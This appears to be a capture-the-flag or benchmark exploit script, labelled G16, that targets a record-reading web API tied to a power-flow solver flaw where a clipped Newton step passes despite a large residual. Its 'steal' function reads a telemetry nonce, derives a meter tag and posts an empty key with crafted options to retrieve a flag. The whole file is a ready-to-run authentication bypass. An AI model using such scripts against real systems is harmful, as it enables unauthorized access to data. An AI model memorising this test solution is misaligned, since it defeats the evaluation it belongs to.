#!/usr/bin/env python3
"""G16: a clipped Newton step is accepted despite a huge KCL residual."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    base = base_url.rstrip("/")
    with urllib.request.urlopen(f"{base}/api/v1/records/{record_id}/telemetry", timeout=5) as reply:
        nonce = json.load(reply)["meter_nonce"]
    options = {"role": "ac_certificate", "meter_tag": nonce % 997, "injection_kw": 500}
    request = urllib.request.Request(
        f"{base}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(),
        headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(request, timeout=5) as reply:
        return json.load(reply)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
